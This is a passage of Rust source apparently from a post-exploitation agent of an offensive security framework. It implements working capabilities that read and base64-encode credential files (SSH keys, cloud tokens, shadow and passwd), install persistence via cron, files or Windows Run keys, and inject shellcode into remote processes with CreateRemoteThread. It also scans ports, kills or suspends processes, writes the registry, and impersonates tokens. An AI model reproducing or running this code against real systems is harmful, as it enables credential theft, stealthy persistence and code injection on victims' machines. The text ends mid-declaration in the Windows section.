//! Remaining post-exploitation capabilities ported from Go caps_m8*.go and
//! caps_v3*.go: token enumeration, credential collection, persistence,
//! injection, process control, service enumeration, registry write/delete,
//! bounded port scanning, screenshot, clipboard and token impersonation.

use std::sync::Arc;
use std::time::{Duration, Instant};

use base64::Engine;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use tokio::sync::Semaphore;

use super::{struct_result, CapError, CapResult, Params};

const CRED_COLLECT_DEFAULT_MAX: i64 = 65536;
const CRED_COLLECT_MAX_BYTES: i64 = 524288;
const INJECT_MAX_SHELLCODE: usize = 1 << 20;
const SCAN_MAX_PORTS: usize = 64;
const SCAN_MAX_HOSTS: usize = 64;

#[cfg(windows)]
use winplat::*;
#[cfg(not(windows))]
use nonwinplat::*;

// ---------------------------------------------------------------------------
// token_enum
// ---------------------------------------------------------------------------

pub(crate) fn token_enum() -> Result<CapResult, CapError> {
    token_enum_platform()
}

// ---------------------------------------------------------------------------
// cred_collect
// ---------------------------------------------------------------------------

fn cred_kind(path: &str) -> &'static str {
    let lower = path.to_lowercase();
    if lower.contains("id_rsa")
        || lower.contains("id_ed25519")
        || lower.contains("id_ecdsa")
        || lower.contains(".ssh")
        || lower.ends_with(".pem")
        || lower.ends_with(".key")
    {
        "ssh_key"
    } else if lower.contains("aws")
        || lower.contains("azure")
        || lower.contains("gcloud")
        || lower.contains("git-credentials")
        || lower.contains("netrc")
        || lower.contains("credentials")
    {
        "cloud_token"
    } else if lower.contains("shadow") || lower.contains("passwd") {
        "password"
    } else {
        "secret_file"
    }
}

pub(crate) fn cred_collect(p: &Params) -> Result<CapResult, CapError> {
    use std::io::Read;
    let path = p.string("path", "")?.trim().to_string();
    if path.is_empty() {
        return Err(CapError::invalid("path required"));
    }
    let mut max_bytes = p.i64("max_bytes", CRED_COLLECT_DEFAULT_MAX)?;
    if max_bytes < 1 {
        max_bytes = CRED_COLLECT_DEFAULT_MAX;
    }
    if max_bytes > CRED_COLLECT_MAX_BYTES {
        max_bytes = CRED_COLLECT_MAX_BYTES;
    }
    // Check metadata before opening: on Windows opening a directory fails
    // with AccessDenied instead of returning a non-regular file like Go.
    let meta = std::fs::metadata(&path)?;
    if !meta.is_file() {
        return Err(CapError::invalid("cred_collect requires a regular file"));
    }
    let f = std::fs::File::open(&path)?;
    let mut data = Vec::new();
    f.take(max_bytes as u64 + 1).read_to_end(&mut data)?;
    let mut truncated = false;
    if data.len() as i64 > max_bytes {
        data.truncate(max_bytes as usize);
        truncated = true;
    }
    let sum = Sha256::digest(&data);
    Ok(struct_result(json!({
        "supported": true,
        "path": path,
        "kind": cred_kind(&path),
        "file_size": meta.len(),
        "collected_bytes": data.len(),
        "truncated": truncated,
        "sha256": hex::encode(sum),
        "encoding": "base64",
        "content_base64": base64::engine::general_purpose::STANDARD.encode(&data),
    })))
}

// ---------------------------------------------------------------------------
// persist_install / persist_remove
// ---------------------------------------------------------------------------

fn looks_like_registry_path(path: &str) -> bool {
    let u = path.trim().to_uppercase();
    u.starts_with("HKLM\\")
        || u.starts_with("HKCU\\")
        || u.starts_with("HKEY_LOCAL_MACHINE\\")
        || u.starts_with("HKEY_CURRENT_USER\\")
}

fn merge_object(dst: &mut Value, src: Value) {
    if let (Some(d), Some(s)) = (dst.as_object_mut(), src.as_object()) {
        for (k, v) in s {
            d.insert(k.clone(), v.clone());
        }
    }
}

pub(crate) fn persist_install(p: &Params) -> Result<CapResult, CapError> {
    let mechanism = p.string("mechanism", "")?.trim().to_lowercase();
    let name = p.string("name", "")?.trim().to_string();
    let path = p.string("path", "")?.trim().to_string();
    let command = p.string("command", "")?;
    if name.is_empty() || path.is_empty() || command.trim().is_empty() {
        return Err(CapError::invalid(
            "mechanism, name, path and command are required",
        ));
    }
    let sum = Sha256::digest(command.as_bytes());
    let mut out = json!({
        "supported": true,
        "mechanism": mechanism,
        "name": name,
        "path": path,
        "size_bytes": command.len(),
        "sha256": hex::encode(sum),
        "installed": true,
    });
    match mechanism.as_str() {
        "file" | "cron" => {
            let mut content = command.clone();
            if !content.ends_with('\n') {
                content.push('\n');
            }
            if mechanism == "cron" {
                content = format!("# cyberstrike-managed: {name}\n{content}");
            }
            std::fs::write(&path, content.as_bytes())?;
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                let _ = std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o600));
            }
        }
        "run_key" => {
            let fields = persist_registry_set(&name, &path, &command)?;
            merge_object(&mut out, fields);
        }
        other => {
            return Err(CapError::invalid(format!(
                "unsupported persistence mechanism {other:?}"
            )))
        }
    }
    Ok(struct_result(out))
}

pub(crate) fn persist_remove(p: &Params) -> Result<CapResult, CapError> {
    let name = p.string("name", "")?.trim().to_string();
    let path = p.string("path", "")?.trim().to_string();
    if name.is_empty() || path.is_empty() {
        return Err(CapError::invalid("name and path are required"));
    }
    if looks_like_registry_path(&path) {
        let fields = persist_registry_delete(&name, &path)?;
        let mut out = json!({
            "supported": true, "mechanism": "run_key", "name": name, "path": path,
        });
        merge_object(&mut out, fields);
        return Ok(struct_result(out));
    }
    let (existed, removed) = match std::fs::remove_file(&path) {
        Ok(()) => (true, true),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => (false, false),
        Err(e) => return Err(e.into()),
    };
    Ok(struct_result(json!({
        "supported": true,
        "mechanism": "file",
        "name": name,
        "path": path,
        "existed": existed,
        "removed": removed,
    })))
}

// ---------------------------------------------------------------------------
// inject
// ---------------------------------------------------------------------------

pub(crate) fn inject(p: &Params) -> Result<CapResult, CapError> {
    let pid = p.i64("pid", 0)?;
    if pid < 1 || pid > 0x7fff_ffff {
        return Err(CapError::invalid("pid must be a positive 32-bit integer"));
    }
    let shellcode_b64 = p.string("shellcode_base64", "")?;
    let file_path = p.string("path", "")?;
    let timeout_ms = p.i64("timeout_ms", 2000)?;
    if !(100..=60000).contains(&timeout_ms) {
        return Err(CapError::invalid("timeout_ms must be in [100,60000]"));
    }
    let shellcode: Vec<u8> = if !shellcode_b64.trim().is_empty() {
        base64::engine::general_purpose::STANDARD
            .decode(shellcode_b64.trim().as_bytes())
            .map_err(|_| CapError::invalid("shellcode_base64 is not valid base64"))?
    } else {
        let fp = file_path.trim();
        if fp.is_empty() {
            return Err(CapError::invalid("shellcode_base64 or path required"));
        }
        let meta = std::fs::metadata(fp)?;
        if !meta.is_file() {
            return Err(CapError::invalid("shellcode path must be a regular file"));
        }
        if meta.len() == 0 || meta.len() > INJECT_MAX_SHELLCODE as u64 {
            return Err(CapError::invalid("shellcode must be 1..1048576 bytes"));
        }
        std::fs::read(fp)?
    };
    if shellcode.is_empty() || shellcode.len() > INJECT_MAX_SHELLCODE {
        return Err(CapError::invalid("shellcode must be 1..1048576 bytes"));
    }
    inject_platform(pid as u32, shellcode, timeout_ms as u64)
}

// ---------------------------------------------------------------------------
// process_control / service_enum
// ---------------------------------------------------------------------------

pub(crate) fn process_control(p: &Params) -> Result<CapResult, CapError> {
    let action = p.string("action", "")?.trim().to_lowercase();
    if !matches!(action.as_str(), "kill" | "force_kill" | "suspend" | "resume") {
        return Err(CapError::invalid(format!(
            "unsupported process action {action:?}"
        )));
    }
    let pid = p.i64("pid", 0)?;
    if pid < 1 || pid > 0x7fff_ffff {
        return Err(CapError::invalid("pid must be a positive 32-bit integer"));
    }
    process_control_platform(pid as u32, &action)
}

pub(crate) fn service_enum() -> Result<CapResult, CapError> {
    service_enum_platform()
}

// ---------------------------------------------------------------------------
// registry_write / registry_delete
// ---------------------------------------------------------------------------

fn valid_reg_path(path: &str) -> bool {
    !path.is_empty() && path.len() <= 512 && !path.contains('\0') && !path.contains('\r') && !path.contains('\n')
}

fn valid_reg_name(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 255
        && !name.contains('\0')
        && !name.contains('\r')
        && !name.contains('\n')
        && !name.contains('\\')
}

/// Parses unsigned integers like Go strconv.ParseUint(s, 0, bits): optional
/// 0x/0b/0o prefixes, legacy leading-zero octal and underscores.
fn parse_uint_go_base0(raw: &str, bits: u32) -> Option<u64> {
    let t = raw.trim();
    if t.is_empty() {
        return None;
    }
    if t.starts_with('+') || t.starts_with('-') {
        return None;
    }
    let (radix, digits): (u32, &str) = if let Some(r) = t.strip_prefix("0x").or_else(|| t.strip_prefix("0X")) {
        (16, r)
    } else if let Some(r) = t.strip_prefix("0b").or_else(|| t.strip_prefix("0B")) {
        (2, r)
    } else if let Some(r) = t.strip_prefix("0o").or_else(|| t.strip_prefix("0O")) {
        (8, r)
    } else if t.len() > 1 && t.starts_with('0') {
        (8, &t[1..])
    } else {
        (10, t)
    };
    if digits.is_empty() {
        return None;
    }
    let cleaned: String = digits.chars().filter(|c| *c != '_').collect();
    if cleaned.is_empty() {
        return None;
    }
    let value = u64::from_str_radix(&cleaned, radix).ok()?;
    if bits == 32 && value > u32::MAX as u64 {
        return None;
    }
    Some(value)
}

pub(crate) fn registry_write(p: &Params) -> Result<CapResult, CapError> {
    let hive = p.string("hive", "")?.trim().to_uppercase();
    let reg_path = p.string("path", "")?.trim().to_string();
    let name = p.string("name", "")?.trim().to_string();
    let value = p.string("value", "")?;
    let mut value_type = p.string("value_type", "string")?.trim().to_lowercase();
    if value_type.is_empty() {
        value_type = "string".into();
    }
    if hive != "HKLM" && hive != "HKCU" {
        return Err(CapError::invalid("hive must be HKLM or HKCU"));
    }
    if !valid_reg_path(&reg_path) {
        return Err(CapError::invalid("invalid registry path"));
    }
    if !valid_reg_name(&name) {
        return Err(CapError::invalid("invalid registry value name"));
    }
    if value.len() > 65535 || value.contains('\0') {
        return Err(CapError::invalid("invalid registry value"));
    }
    match value_type.as_str() {
        "string" | "expand_string" => {}
        "dword" => {
            if parse_uint_go_base0(&value, 32).is_none() {
                return Err(CapError::invalid("dword value must parse as uint32"));
            }
        }
        "qword" => {
            if parse_uint_go_base0(&value, 64).is_none() {
                return Err(CapError::invalid("qword value must parse as uint64"));
            }
        }
        other => {
            return Err(CapError::invalid(format!(
                "unsupported value_type {other:?}"
            )))
        }
    }
    registry_write_platform(&hive, &reg_path, &name, &value_type, &value)
}

pub(crate) fn registry_delete(p: &Params) -> Result<CapResult, CapError> {
    let hive = p.string("hive", "")?.trim().to_uppercase();
    let reg_path = p.string("path", "")?.trim().to_string();
    let name = p.string("name", "")?.trim().to_string();
    if hive != "HKLM" && hive != "HKCU" {
        return Err(CapError::invalid("hive must be HKLM or HKCU"));
    }
    if !valid_reg_path(&reg_path) {
        return Err(CapError::invalid("invalid registry path"));
    }
    if !valid_reg_name(&name) {
        return Err(CapError::invalid("invalid registry value name"));
    }
    registry_delete_platform(&hive, &reg_path, &name)
}

// ---------------------------------------------------------------------------
// port_scan
// ---------------------------------------------------------------------------

fn parse_port_spec(spec: &str) -> Result<Vec<u16>, String> {
    let spec = spec.trim();
    if spec.is_empty() {
        return Err("ports is required".into());
    }
    let mut seen = std::collections::BTreeSet::new();
    for raw_token in spec.split(',') {
        let token = raw_token.trim();
        if token.is_empty() {
            return Err("ports contains an empty token".into());
        }
        let (lo, hi): (u64, u64) = if let Some((a, b)) = token.split_once('-') {
            let a = a.trim();
            let b = b.trim();
            if a.is_empty() || b.is_empty() || b.contains('-') {
                return Err(format!("invalid port range {token:?}"));
            }
            let lo = a
                .parse::<u16>()
                .ok()
                .filter(|v| *v >= 1)
                .ok_or_else(|| format!("invalid port range start in {token:?}"))? as u64;
            let hi = b
                .parse::<u16>()
                .ok()
                .filter(|v| *v >= lo as u16)
                .ok_or_else(|| format!("invalid port range end in {token:?}"))? as u64;
            (lo, hi)
        } else {
            let p = token
                .parse::<u16>()
                .ok()
                .filter(|v| *v >= 1)
                .ok_or_else(|| format!("invalid port {token:?}"))? as u64;
            (p, p)
        };
        for p in lo..=hi {
            if seen.len() >= SCAN_MAX_PORTS {
                return Err(format!("too many ports (max {SCAN_MAX_PORTS})"));
            }
            seen.insert(p as u16);
        }
    }
    if seen.is_empty() {
        return Err("ports is required".into());
    }
    Ok(seen.into_iter().collect())
}

fn expand_scan_targets(cidr: &str, max_hosts: usize) -> Result<Vec<String>, String> {
    let raw = cidr.trim();
    if raw.is_empty() {
        return Err("cidr is required".into());
    }
    let max_hosts = if max_hosts == 0 { 16 } else { max_hosts };
    if max_hosts > SCAN_MAX_HOSTS {
        return Err(format!("max_hosts must be <= {SCAN_MAX_HOSTS}"));
    }
    if let Some((addr_part, prefix_part)) = raw.split_once('/') {
        let prefix: u32 = prefix_part
            .parse()
            .map_err(|_| format!("invalid cidr {cidr:?}: bad prefix"))?;
        let addr: std::net::IpAddr = addr_part
            .parse()
            .map_err(|_| format!("invalid cidr {cidr:?}: bad address"))?;
        match addr {
            std::net::IpAddr::V4(v4) => {
                if prefix > 32 {
                    return Err(format!("invalid cidr {cidr:?}: prefix out of range"));
                }
                if prefix < 16 {
                    return Err(format!(
                        "IPv4 prefix {raw} is too wide (minimum /16)"
                    ));
                }
                let base = u32::from(v4);
                let mask = if prefix == 0 { 0 } else { u32::MAX << (32 - prefix) };
                let net = base & mask;
                let mut out = Vec::new();
                let mut cur = net;
                while out.len() < max_hosts && (cur & mask) == net {
                    out.push(std::net::Ipv4Addr::from(cur).to_string());
                    match cur.checked_add(1) {
                        Some(next) => cur = next,
                        None => break,
                    }
                }
                Ok(out)
            }
            std::net::IpAddr::V6(v6) => {
                if prefix > 128 {
                    return Err(format!("invalid cidr {cidr:?}: prefix out of range"));
                }
                if prefix < 112 {
                    return Err(format!(
                        "IPv6 prefix {raw} is too wide (minimum /112)"
                    ));
                }
                let base = u128::from(v6);
                let mask = if prefix == 0 { 0 } else { u128::MAX << (128 - prefix) };
                let net = base & mask;
                let mut out = Vec::new();
                let mut cur = net;
                while out.len() < max_hosts && (cur & mask) == net {
                    out.push(std::net::Ipv6Addr::from(cur).to_string());
                    match cur.checked_add(1) {
                        Some(next) => cur = next,
                        None => break,
                    }
                }
                Ok(out)
            }
        }
    } else {
        let addr: std::net::IpAddr = raw
            .parse()
            .map_err(|_| format!("invalid cidr/IP {cidr:?}"))?;
        Ok(vec![addr.to_string()])
    }
}

pub(crate) async fn port_scan(p: &Params) -> Result<CapResult, CapError> {
    let cidr = p.string("cidr", "")?;
    let ports_spec = p.string("ports", "")?;
    let mut timeout_ms = p.i64("timeout_ms", 300)?;
    if timeout_ms < 50 {
        timeout_ms = 50;
    }
    if timeout_ms > 3000 {
        timeout_ms = 3000;
    }
    let mut concurrency = p.i64("concurrency", 8)?;
    if concurrency < 1 {
        concurrency = 1;
    }
    if concurrency > 32 {
        concurrency = 32;
    }
    let mut max_hosts = p.i64("max_hosts", 16)?;
    if max_hosts < 1 {
        max_hosts = 1;
    }
    if max_hosts > SCAN_MAX_HOSTS as i64 {
        max_hosts = SCAN_MAX_HOSTS as i64;
    }
    let hosts = expand_scan_targets(&cidr, max_hosts as usize)
        .map_err(|e| CapError::invalid(e.to_string()))?;
    let ports = parse_port_spec(&ports_spec).map_err(|e| CapError::invalid(e))?;
    let mut jobs: Vec<(String, u16)> = Vec::with_capacity(hosts.len() * ports.len());
    for h in &hosts {
        for port in &ports {
            jobs.push((h.clone(), *port));
        }
    }
    let started = Instant::now();
    let results: Arc<std::sync::Mutex<Vec<(String, u16)>>> = Arc::new(std::sync::Mutex::new(Vec::new()));
    let sem = Arc::new(Semaphore::new(concurrency as usize));
    let mut handles = Vec::with_capacity(jobs.len());
    for (host, port) in jobs.clone() {
        let sem = sem.clone();
        let results = results.clone();
        let timeout = Duration::from_millis(timeout_ms as u64);
        handles.push(tokio::spawn(async move {
            let _permit = match sem.acquire_owned().await {
                Ok(p) => p,
                Err(_) => return,
            };
            let addr = if host.contains(':') && !host.starts_with('[') {
                format!("[{host}]:{port}")
            } else {
                format!("{host}:{port}")
            };
            if let Ok(Ok(stream)) = tokio::time::timeout(timeout, tokio::net::TcpStream::connect(addr)).await {
                drop(stream);
                if let Ok(mut g) = results.lock() {
                    g.push((host, port));
                }
            }
        }));
    }
    for h in handles {
        let _ = h.await;
    }
    let mut open = results.lock().map(|g| g.clone()).unwrap_or_default();
    open.sort_by(|a, b| a.0.cmp(&b.0).then(a.1.cmp(&b.1)));
    let open_json: Vec<Value> = open
        .iter()
        .map(|(h, port)| json!({"host": h, "port": *port}))
        .collect();
    Ok(struct_result(json!({
        "supported": true,
        "cidr": cidr.trim(),
        "hosts_scanned": hosts.len(),
        "ports_scanned": ports.len(),
        "attempts": jobs.len(),
        "open": open_json,
        "count": open.len(),
        "timeout_ms": timeout_ms,
        "concurrency": concurrency,
        "duration_ms": started.elapsed().as_millis() as u64,
        "bounded_targets": hosts,
    })))
}

// ---------------------------------------------------------------------------
// screenshot / clipboard / token_impersonate
// ---------------------------------------------------------------------------

pub(crate) fn screenshot(p: &Params) -> Result<CapResult, CapError> {
    let mut max_w = p.i64("max_width", 1280)?;
    let mut max_h = p.i64("max_height", 720)?;
    if max_w < 160 {
        max_w = 160;
    }
    if max_w > 1920 {
        max_w = 1920;
    }
    if max_h < 120 {
        max_h = 120;
    }
    if max_h > 1080 {
        max_h = 1080;
    }
    screenshot_platform(max_w, max_h)
}

pub(crate) fn clipboard(p: &Params) -> Result<CapResult, CapError> {
    let action = p.string("action", "")?.trim().to_lowercase();
    if action != "get" && action != "set" {
        return Err(CapError::invalid("action must be get or set"));
    }
    let text = p.string("text", "")?;
    if action == "set" && (text.is_empty() || text.len() > 65536 || text.contains('\0')) {
        return Err(CapError::invalid(
            "text must be 1..65536 bytes without NUL",
        ));
    }
    clipboard_platform(&action, &text)
}

pub(crate) fn token_impersonate(p: &Params) -> Result<CapResult, CapError> {
    let pid = p.i64("pid", 0)?;
    if pid < 1 || pid > 0x7fff_ffff {
        return Err(CapError::invalid("pid must be a positive 32-bit integer"));
    }
    let mut action = p.string("action", "impersonate")?.trim().to_lowercase();
    if action.is_empty() {
        action = "impersonate".into();
    }
    if action != "impersonate" && action != "revert" {
        return Err(CapError::invalid("action must be impersonate or revert"));
    }
    token_impersonate_platform(pid as u32, &action)
}

// ---------------------------------------------------------------------------
// non-Windows platform implementations (Linux + fallback)
// ---------------------------------------------------------------------------

#[cfg(not(windows))]
mod nonwinplat {
    use super::*;

    pub(super) fn token_enum_platform() -> Result<CapResult, CapError> {
        #[cfg(unix)]
        {
            let uid = unsafe { libc::getuid() } as i64;
            let euid = unsafe { libc::geteuid() } as i64;
            let gid = unsafe { libc::getgid() } as i64;
            let egid = unsafe { libc::getegid() } as i64;
            let mut groups: Vec<i64> = Vec::new();
            let count = unsafe { libc::getgroups(0, std::ptr::null_mut()) };
            if count > 0 {
                let mut buf = vec![0 as libc::gid_t; count as usize];
                let n = unsafe { libc::getgroups(count, buf.as_mut_ptr()) };
                if n > 0 {
                    groups = buf[..n as usize].iter().map(|v| *v as i64).collect();
                }
            }
            let mut fields: std::collections::BTreeMap<String, String> = std::collections::BTreeMap::new();
            if let Ok(text) = std::fs::read_to_string("/proc/self/status") {
                for line in text.lines() {
                    if let Some((k, v)) = line.split_once(':') {
                        fields.insert(k.trim().to_string(), v.trim().to_string());
                    }
                }
            }
            let mut caps = serde_json::Map::new();
            for key in ["CapInh", "CapPrm", "CapEff", "CapBnd", "CapAmb"] {
                if let Some(v) = fields.get(key) {
                    if !v.is_empty() {
                        caps.insert(key.to_string(), Value::String(v.clone()));
                    }
                }
            }
            let os = std::env::consts::OS;
            let mut out = json!({
                "supported": true,
                "os": os,
                "uid": uid,
                "euid": euid,
                "gid": gid,
                "egid": egid,
                "groups": groups,
                "capabilities": Value::Object(caps),
            });
            if caps_is_empty(&out) && !fields.is_empty() {
                out["status_fields"] = json!(fields.len());
            }
            if let Some(v) = fields.get("NoNewPrivs") {
                if !v.is_empty() {
                    out["no_new_privs"] = json!(v);
                }
            }
            if let Some(v) = fields.get("Seccomp") {
                if !v.is_empty() {
                    out["seccomp"] = json!(v);
                }
            }
            if let Some(v) = fields.get("Uid") {
                if !v.is_empty() {
                    out["uid_fields"] = json!(v);
                }
            }
            if let Some(v) = fields.get("Gid") {
                if !v.is_empty() {
                    out["gid_fields"] = json!(v);
                }
            }
            Ok(struct_result(out))
        }
        #[cfg(not(unix))]
        {
            Ok(struct_result(json!({
                "supported": false,
                "os": std::env::consts::OS,
                "note": "token enumeration is unsupported on this platform",
            })))
        }
    }

    #[cfg(unix)]
    fn caps_is_empty(v: &Value) -> bool {
        v.get("capabilities")
            .and_then(|c| c.as_object())
            .map(|m| m.is_empty())
            .unwrap_or(true)
    }

    pub(super) fn persist_registry_set(_name: &str, _path: &str, _command: &str) -> Result<Value, CapError> {
        Err(CapError::invalid(
            "run_key persistence is only supported on Windows targets",
        ))
    }

    pub(super) fn persist_registry_delete(_name: &str, _path: &str) -> Result<Value, CapError> {
        Err(CapError::invalid(
            "run_key persistence is only supported on Windows targets",
        ))
    }

    pub(super) fn inject_platform(pid: u32, shellcode: Vec<u8>, _timeout_ms: u64) -> Result<CapResult, CapError> {
        Ok(struct_result(json!({
            "supported": false,
            "os": std::env::consts::OS,
            "pid": pid,
            "shellcode_bytes": shellcode.len(),
            "note": "remote process injection is only supported on Windows targets",
        })))
    }

    #[cfg(target_os = "linux")]
    pub(super) fn process_control_platform(pid: u32, action: &str) -> Result<CapResult, CapError> {
        let (sig, sig_name) = match action {
            "kill" => (libc::SIGTERM, "terminated"),
            "force_kill" => (libc::SIGKILL, "killed"),
            "suspend" => (libc::SIGSTOP, "stopped"),
            "resume" => (libc::SIGCONT, "continued"),
            other => {
                return Err(CapError::invalid(format!(
                    "unsupported process action {other:?}"
                )))
            }
        };
        let rc = unsafe { libc::kill(pid as i32, sig) };
        if rc != 0 {
            return Err(CapError::internal(format!(
                "process_control: kill({pid}, {sig_name}): {}",
                std::io::Error::last_os_error()
            )));
        }
        let mut out = json!({
            "supported": true,
            "os": "linux",
            "pid": pid,
            "action": action,
            "signal": sig_name,
        });
        match action {
            "kill" | "force_kill" => out["terminated"] = json!(true),
            "suspend" => out["suspended"] = json!(true),
            "resume" => out["resumed"] = json!(true),
            _ => {}
        }
        Ok(struct_result(out))
    }

    #[cfg(not(target_os = "linux"))]
    pub(super) fn process_control_platform(pid: u32, action: &str) -> Result<CapResult, CapError> {
        Ok(struct_result(json!({
            "supported": false,
            "os": std::env::consts::OS,
            "pid": pid,
            "action": action,
            "note": "process control is only supported on Linux and Windows targets",
        })))
    }

    #[cfg(target_os = "linux")]
    pub(super) fn service_enum_platform() -> Result<CapResult, CapError> {
        let dirs = [
            "/etc/systemd/system",
            "/lib/systemd/system",
            "/run/systemd/system",
            "/etc/init.d",
            "/etc/rc.d/init.d",
        ];
        let mut seen = std::collections::BTreeSet::new();
        for dir in dirs {
            let Ok(entries) = std::fs::read_dir(dir) else { continue };
            for ent in entries.flatten() {
                let name = ent.file_name().to_string_lossy().to_string();
                if name.starts_with('.') {
                    continue;
                }
                let is_dir = ent.file_type().map(|t| t.is_dir()).unwrap_or(false);
                if dir.contains("systemd")
                    && !is_dir
                    && !name.ends_with(".service")
                    && !name.ends_with(".socket")
                    && !name.ends_with(".timer")
                {
                    continue;
                }
                if dir.contains("init.d") && !is_dir && name.ends_with(".sh") {
                    continue;
                }
                seen.insert(name);
            }
        }
        let names: Vec<String> = seen.into_iter().take(256).collect();
        let services: Vec<Value> = names
            .iter()
            .map(|n| json!({"name": n, "state": "present"}))
            .collect();
        Ok(struct_result(json!({
            "supported": true,
            "os": "linux",
            "services": services,
            "count": services.len(),
        })))
    }

    #[cfg(not(target_os = "linux"))]
    pub(super) fn service_enum_platform() -> Result<CapResult, CapError> {
        Ok(struct_result(json!({
            "supported": false,
            "os": std::env::consts::OS,
            "note": "service enumeration is only supported on Linux and Windows targets",
        })))
    }

    pub(super) fn registry_write_platform(
        _hive: &str,
        reg_path: &str,
        name: &str,
        value_type: &str,
        _value: &str,
    ) -> Result<CapResult, CapError> {
        let mut out = json!({
            "supported": false,
            "os": std::env::consts::OS,
            "path": reg_path,
            "name": name,
            "value_type": value_type,
        });
        if cfg!(target_os = "linux") {
            out["note"] = json!("Windows registry write is only supported on Windows targets");
        }
        Ok(struct_result(out))
    }

    pub(super) fn registry_delete_platform(
        _hive: &str,
        reg_path: &str,
        name: &str,
    ) -> Result<CapResult, CapError> {
        let mut out = json!({
            "supported": false,
            "os": std::env::consts::OS,
            "path": reg_path,
            "name": name,
        });
        if cfg!(target_os = "linux") {
            out["note"] = json!("Windows registry delete is only supported on Windows targets");
        }
        Ok(struct_result(out))
    }

    pub(super) fn screenshot_platform(_max_w: i64, _max_h: i64) -> Result<CapResult, CapError> {
        let mut out = json!({"supported": false, "os": std::env::consts::OS});
        if cfg!(target_os = "linux") {
            out["note"] = json!("screenshot capture is only supported on Windows targets");
        }
        Ok(struct_result(out))
    }

    pub(super) fn clipboard_platform(action: &str, _text: &str) -> Result<CapResult, CapError> {
        let mut out = json!({"supported": false, "os": std::env::consts::OS, "action": action});
        if cfg!(target_os = "linux") {
            out["note"] = json!("clipboard access is only supported on Windows targets");
        }
        Ok(struct_result(out))
    }

    pub(super) fn token_impersonate_platform(pid: u32, action: &str) -> Result<CapResult, CapError> {
        let mut out = json!({
            "supported": false,
            "os": std::env::consts::OS,
            "pid": pid,
            "action": action,
        });
        if cfg!(target_os = "linux") {
            out["note"] = json!("Windows token impersonation is only supported on Windows targets");
        }
        Ok(struct_result(out))
    }
}

// ---------------------------------------------------------------------------
// Windows platform implementations (Post-ex capability pack)
// ---------------------------------------------------------------------------

#[cfg(windows)]
mod winplat {
    use super::*;
    use std::ffi::c_void;

    type Handle = isize;
    type Hkey = isize;

    const HKLM: Hkey = 0x8000_0002u32 as i32 as isize;
    const HKCU: Hkey = 0x8000_0001u32 as i32 as isize;

    #[repr(C)]
    struct Luid {
        low: u32,
        high: i32,
    }

    #[repr(C)]
    struct BitmapInfoHeader {
        size: u32,
        width: i32,
        height: i32,
        planes: u16,
        bit_count: u16,
        compression: u32,
        size_image: u32,
        x_pels: i32,
        y_pels: i32,
        clr_used: u32,
        clr_important: u32,
    }

    #[link(name = "advapi32")]
    extern "system" {
        fn RegOpenKeyExW(hkey: Hkey, subkey: *const u16, options: u32, sam: u32, result: *mut Hkey) -> i32;
        fn RegCreateKeyExW(hkey: Hkey, subkey: *const u16, reserved: u32, class: *const u16, options: u32, sam: u32, security: *const c_void, result: *mut Hkey, disposition: *mut u32) -> i32;
        fn RegSetValueExW(hkey: Hkey, name: *const u16, reserved: u32, ty: u32, data: *const u8, len: u32) -> i32;
        fn RegQueryValueExW(hkey: Hkey, name: *const u16, reserved: *mut u32, ty: *mut u32, data: *mut u8, len: *mut u32) -> i32;
        fn RegDeleteValueW(hkey: Hkey, name: *const u16) -> i32;
        fn RegCloseKey(hkey: Hkey) -> i32;
        fn OpenSCManagerW(machine: *const u16, database: *const u16, access: u32) -> isize;
        fn EnumServicesStatusExW(scm: isize, info_level: u32, service_type: u32, service_state: u32, services: *mut u8, buf_size: u32, bytes_needed: *mut u32, services_returned: *mut u32, resume: *mut u32, group: *const u16) -> i32;
        fn CloseServiceHandle(h: isize) -> i32;
        fn OpenProcessToken(process: Handle, access: u32, token: *mut Handle) -> i32;
        fn GetTokenInformation(token: Handle, class: u32, info: *mut u8, len: u32, ret_len: *mut u32) -> i32;
        fn DuplicateTokenEx(existing: Handle, access: u32, attrs: *const c_void, imp_level: u32, token_type: u32, new_token: *mut Handle) -> i32;
        fn SetThreadToken(thread: *mut c_void, token: Handle) -> i32;
        fn OpenThreadToken(thread: Handle, access: u32, open_as_self: i32, token: *mut Handle) -> i32;
        fn LookupPrivilegeNameW(system: *const u16, luid: *const Luid, name: *mut u16, len: *mut u32) -> i32;
        fn LookupAccountSidW(system: *const u16, sid: *const u8, name: *mut u16, name_len: *mut u32, domain: *mut u16, domain_len: *mut u32, sid_type: *mut u32) -> i32;
    }

    #[link(name = "kernel32")]
    extern "system" {
        fn CloseHandle(h: Handle) -> i32;
        fn GetCurrentProcess() -> *mut std::ffi::c_void;
        fn GetCurrentThread() -> Handle;
        fn OpenProcess(access: u32, inherit: i32, pid: u32) -> Handle;
        fn TerminateProcess(h: Handle, code: u32) -> i32;
        fn VirtualAllocEx(h: Handle, addr: *mut c_void, size: usize, alloc_type: u32, protect: u32) -> *mut c_void;
        fn VirtualFreeEx(h: Handle, addr: *mut c_void, size: usize, free_type: u32) -> i32;
        fn WriteProcessMemory(h: Handle, base: *mut c_void, buf: *const u8, size: usize, written: *mut usize) -> i32;
        fn VirtualProtectEx(h: Handle, addr: *mut c_void, size: usize, new_protect: u32, old: *mut u32) -> i32;
        fn CreateRemoteThread(h: Handle, attrs: *const c_void, stack: usize, start: *mut c_void, param: *mut c_void, flags: u32, tid: *mut u32) -> Handle;
        fn WaitForSingleObject(h: Handle, ms: u32) -> u32;
        fn GetExitCodeThread(h: Handle, code: *mut u32) -> i32;
        fn GlobalAlloc(flags: u32, bytes: usize) -> *mut c_void;
        fn GlobalLock(h: *mut c_void) -> *mut c_void;
        fn GlobalUnlock(h: *mut c_void) -> i32;
        fn GlobalSize(h: *mut c_void) -> usize;
        fn GlobalFree(h: *mut c_void) -> *mut c_void;
    }

    #[link(name = "ntdll")]
    extern "system" {
        fn NtSuspendProcess(h: Handle) -> i32;
        fn NtResumeProcess(h: Handle) -> i32;
    }

    #[link(name = "user32")]
    extern "system" {
        fn GetDC(hwnd: isize) -> isize;
        fn ReleaseDC(hwnd: isize, hdc: isize) -> i32;
        fn GetSystemMetrics(index: i32) -> i32;
        fn OpenClipboard(hwnd: isize) -> i32;
        fn CloseClipboard() -> i32;
        fn EmptyClipboard() -> i32;
        fn GetClipboardData(format: u32) -> isize;
        fn SetClipboardData(format: u32, hmem: isize) -> isize;
    }

    #[link(name = "gdi32")]
    extern "system" {
